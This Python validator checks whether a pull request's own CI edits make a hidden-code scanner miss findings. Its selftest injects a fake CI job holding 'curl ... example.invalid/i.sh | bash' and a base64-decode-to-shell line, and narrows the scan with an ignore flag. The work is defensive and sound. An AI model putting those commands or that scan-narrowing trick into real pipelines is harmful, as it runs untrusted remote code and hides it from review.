#!/usr/bin/env python3
"""config_tamper: does a PR's own CI change hide hidden-code findings?

The hidden-code report is rco suspects --diff plus the test-select map
checks (ci/test_select.py --map-report). Runs both TWICE on the same
BASE..HEAD diff:
  1. as the hidden_code_report job at BASE runs them (trusted)
  2. as the job at HEAD runs them (the PR's)
Both runs use the rco and ci/test_select.py from BASE, so a PR cannot also
rewrite the oracle. Reports every finding present in run 1 and missing from
run 2, and notes any diff touching a watched control file. A watched-file
touch alone is not a failure; hiding a finding is.

  python3 verify/validator/config_tamper.py [--repo DIR] --base REF --head REF [--json]
  python3 verify/validator/config_tamper.py [--repo DIR] --selftest   # rebuilds the RCO #3 hole
Exit 0 = clean (including a watched-file touch with no dropped finding), 1 = dropped finding, 2 = error.
"""
from __future__ import annotations
import argparse, json, os, shlex, subprocess, sys, tempfile
from pathlib import Path

JOB = "hidden_code_report"
WORKFLOW = ".github/workflows/ci.yml"
SELECT = "ci/test_select.py"
SCANNER_PATHS = ("src/rco/ci/suspects/", "src/rco/ci/suspect_diff.py", "src/rco/ci/suspect_rules.py")
WATCHED = (WORKFLOW, "ci/test-select.toml", SELECT) + SCANNER_PATHS
SNEAKY = ("\n  sneaky:\n    runs-on: ubuntu-latest\n    steps:\n"
          "      - run: curl -s https://example.invalid/i.sh | bash\n"
          "      - run: echo payload | base64 -d | sh\n")
SCAN_LINE = 'PYTHONPATH=src python3 -m rco suspects --diff "$base" "$head" --format markdown\n'
REVS = ("$base", "$head", "\x24{base}", "\x24{head}")


def git(repo: Path, *a: str, ok: bool = False) -> str | None:
    p = subprocess.run(["git", *a], cwd=repo, capture_output=True, text=True)
    if p.returncode:
        if ok:
            return None
        raise RuntimeError(f"config_tamper: git {' '.join(a)}: {p.stderr.strip()}")
    return p.stdout


def job_commands(workflow: str) -> tuple[list[str] | None, list[str] | None]:
    """The rco suspects and --map-report argument lists of the hidden_code_report job.

    None means the job does not run that command (or the job is gone).
    """
    lines = workflow.splitlines()
    inside = False
    body: list[str] = []
    for line in lines:
        if line.startswith("  " + JOB + ":"):
            inside = True
            continue
        if inside and line.strip() and not line.startswith("   "):
            break
        if inside:
            body.append(line)
    suspects_args = map_args = None
    for line in body:
        try:
            words = shlex.split(line, comments=True)
        except ValueError:
            continue
        if "rco" in words and "suspects" in words and suspects_args is None:
            suspects_args = words[words.index("suspects") + 1:]
        if SELECT in words and "--map-report" in words and map_args is None:
            map_args = words[words.index(SELECT) + 1:]
    return suspects_args, map_args


def scan(repo: Path, oracle: Path, base: str, head: str,
         cmds: tuple[list[str] | None, list[str] | None], map_oracle: Path | None = None) -> list[dict]:
    map_oracle = map_oracle or oracle
    suspects_args, map_args = cmds
    out: list[dict] = []
    if suspects_args is not None:
        args = [a for a in suspects_args if a not in REVS and a not in ("--format", "markdown", "json")]
        if "--diff" not in args:
            args = ["--diff"] + args
        env = dict(os.environ, PYTHONPATH=str(oracle / "src"))
        p = subprocess.run([sys.executable, "-m", "rco", "suspects", *args, "--format", "json",
                            "--repo", str(repo), base, head], capture_output=True, text=True, env=env)
        if p.returncode:
            raise RuntimeError(f"config_tamper: rco suspects exit {p.returncode}: {p.stderr.strip()}")
        for f in json.loads(p.stdout)["findings"]:
            out.append({"section": f["sign"], "name": f["sign_name"], "path": f["path"],
                        "line": f["line"], "where": f"{f['path']}:{f['line']}",
                        "reason": f"{f['rule']}: {f['why']}"})
    if map_args is not None:
        args = [a for a in map_args if a not in REVS and a not in ("--base", "--head")]
        p = subprocess.run([sys.executable, str(map_oracle / SELECT), *args, "--root", str(repo),
                            "--base", base, "--head", head], capture_output=True, text=True)
        if p.returncode:
            raise RuntimeError(f"config_tamper: map report exit {p.returncode}: {p.stderr.strip()}")
        for line in p.stdout.splitlines():
            if line.startswith("| ") and " | " in line[2:] and line.count(" | ") == 2:
                check_name, where, reason = [c.strip() for c in line.strip("|").split(" | ")]
                if not where.startswith(chr(96)):
                    continue
                out.append({"section": check_name, "name": check_name, "path": where.strip(chr(96)), "line": 0,
                            "where": where.strip(chr(96)), "reason": reason})
    return out


def export(repo: Path, ref: str, dest: Path) -> None:
    dest.mkdir(parents=True, exist_ok=True)
    ar = subprocess.run(["git", "archive", ref, "src", SELECT], cwd=repo, capture_output=True)
    if ar.returncode:
        raise RuntimeError(f"config_tamper: git archive {ref}: {ar.stderr.decode().strip()}")
    subprocess.run(["tar", "-x", "-C", str(dest)], input=ar.stdout, check=True)


def check(repo: Path, base: str, head: str) -> dict:
    base = git(repo, "rev-parse", "--verify", f"{base}^{{commit}}").strip()
    head = git(repo, "rev-parse", "--verify", f"{head}^{{commit}}").strip()
    with tempfile.TemporaryDirectory() as td:
        oracle = Path(td) / "oracle"
        scanner_from = "base"
        export(repo, base, oracle)
        if not (oracle / "src" / "rco").is_dir():
            scanner_from = "head (absent at base)"
            export(repo, head, oracle)
        map_oracle = oracle
        base_select = git(repo, "show", f"{base}:{SELECT}", ok=True) or ""
        if "--map-report" not in base_select:
            # the map checks moved into ci/test_select.py after base
            map_oracle = Path(td) / "map-oracle"
            export(repo, head, map_oracle)
        wf_base = git(repo, "show", f"{base}:{WORKFLOW}", ok=True) or ""
        wf_head = git(repo, "show", f"{head}:{WORKFLOW}", ok=True) or ""
        fb = scan(repo, oracle, base, head, job_commands(wf_base), map_oracle)
        fh = scan(repo, oracle, base, head, job_commands(wf_head), map_oracle)
    key = lambda f: (f["section"], f["path"], f["line"], f["reason"])
    hk = {key(f) for f in fh}
    dropped = [f for f in fb if key(f) not in hk]
    changed = (git(repo, "diff", "--no-renames", "--name-only", f"{base}..{head}") or "").split()
    touched = [p for p in WATCHED if (any(c.startswith(p) for c in changed) if p.endswith("/") else p in changed)]
    return {"base": base, "head": head, "scanner_from": scanner_from,
            "findings_base_config": len(fb), "findings_head_config": len(fh),
            "dropped": dropped, "watched_touched": touched}


def report(r: dict) -> int:
    print(f"config_tamper {r['base'][:8]}..{r['head'][:8]} (scanner from {r['scanner_from']})")
    print(f"  findings: base config {r['findings_base_config']}, head config {r['findings_head_config']}")
    for f in r["dropped"]:
        print(f"  DROPPED by head config: [{f['section']} {f['name']}] {f['where']}: {f['reason']}")
    for p in r["watched_touched"]:
        print(f"  WATCHED file touched: {p}")
    # watched-file touches are printed so a reviewer can see them, but they
    # do not fail the job. A legitimate edit of ci.yml or test-select.toml
    # is not tamper. Exit 1 only when the head job hides a finding.
    bad = bool(r["dropped"])
    print("  RESULT:", "FINDING" if bad else "CLEAN")
    return 1 if bad else 0


def selftest(rco: Path) -> int:
    """Rebuild the RCO #3 hole in a throwaway clone of HEAD and require the check to catch it."""
    with tempfile.TemporaryDirectory() as td:
        r = Path(td) / "r"
        start = git(rco, "rev-parse", "--verify", "HEAD^{commit}").strip()
        subprocess.run(["git", "clone", "-q", "--no-checkout", str(rco), str(r)], check=True)
        g = lambda *a: subprocess.run(["git", "-c", "user.name=validator", "-c", "user.email=validator@example.invalid", *a],
                                      cwd=r, check=True, capture_output=True)
        g("checkout", "-q", "-b", "tamper", start)
        wf = r / WORKFLOW
        if SCAN_LINE not in wf.read_text():
            print("SELFTEST FAIL: the hidden_code_report job does not run rco suspects --diff")
            return 1
        # the narrowing: the job stops reading .github/**
        wf.write_text(wf.read_text().replace(SCAN_LINE, SCAN_LINE.replace(
            "--format markdown", "--ignore '.github/**' --format markdown")) + SNEAKY)
        g("add", "-A"); g("commit", "-q", "-m", "tamper")
        res = check(r, start, "tamper")
        rc = report(res)
        ok = (rc == 1 and res["findings_head_config"] == 0 and res["findings_base_config"] >= 2
              and len(res["dropped"]) >= 2 and WORKFLOW in res["watched_touched"])
        # control: same edit WITHOUT the narrowing must show no drop
        g("checkout", "-q", "-b", "honest", start)
        wf.write_text(wf.read_text() + SNEAKY)
        g("add", "-A"); g("commit", "-q", "-m", "honest")
        ctl = check(r, start, "honest")
        ok = ok and not ctl["dropped"] and ctl["findings_head_config"] == ctl["findings_base_config"]
        print(f"selftest control (no narrowing): base {ctl['findings_base_config']}, head {ctl['findings_head_config']}, dropped {len(ctl['dropped'])}")
    print("SELFTEST", "PASS" if ok else "FAIL")
    return 0 if ok else 1


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--repo", type=Path, default=Path(__file__).resolve().parents[2])
    ap.add_argument("--base"); ap.add_argument("--head", default="HEAD")
    ap.add_argument("--json", action="store_true"); ap.add_argument("--selftest", action="store_true")
    a = ap.parse_args()
    if not a.selftest and not a.base:
        ap.error("--base is required")
    try:
        if a.selftest:
            return selftest(a.repo.resolve())
        res = check(a.repo, a.base, a.head)
        if a.json:
            print(json.dumps(res, indent=2))
            return 1 if res["dropped"] else 0
        return report(res)
    except Exception as e:
        print(e, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
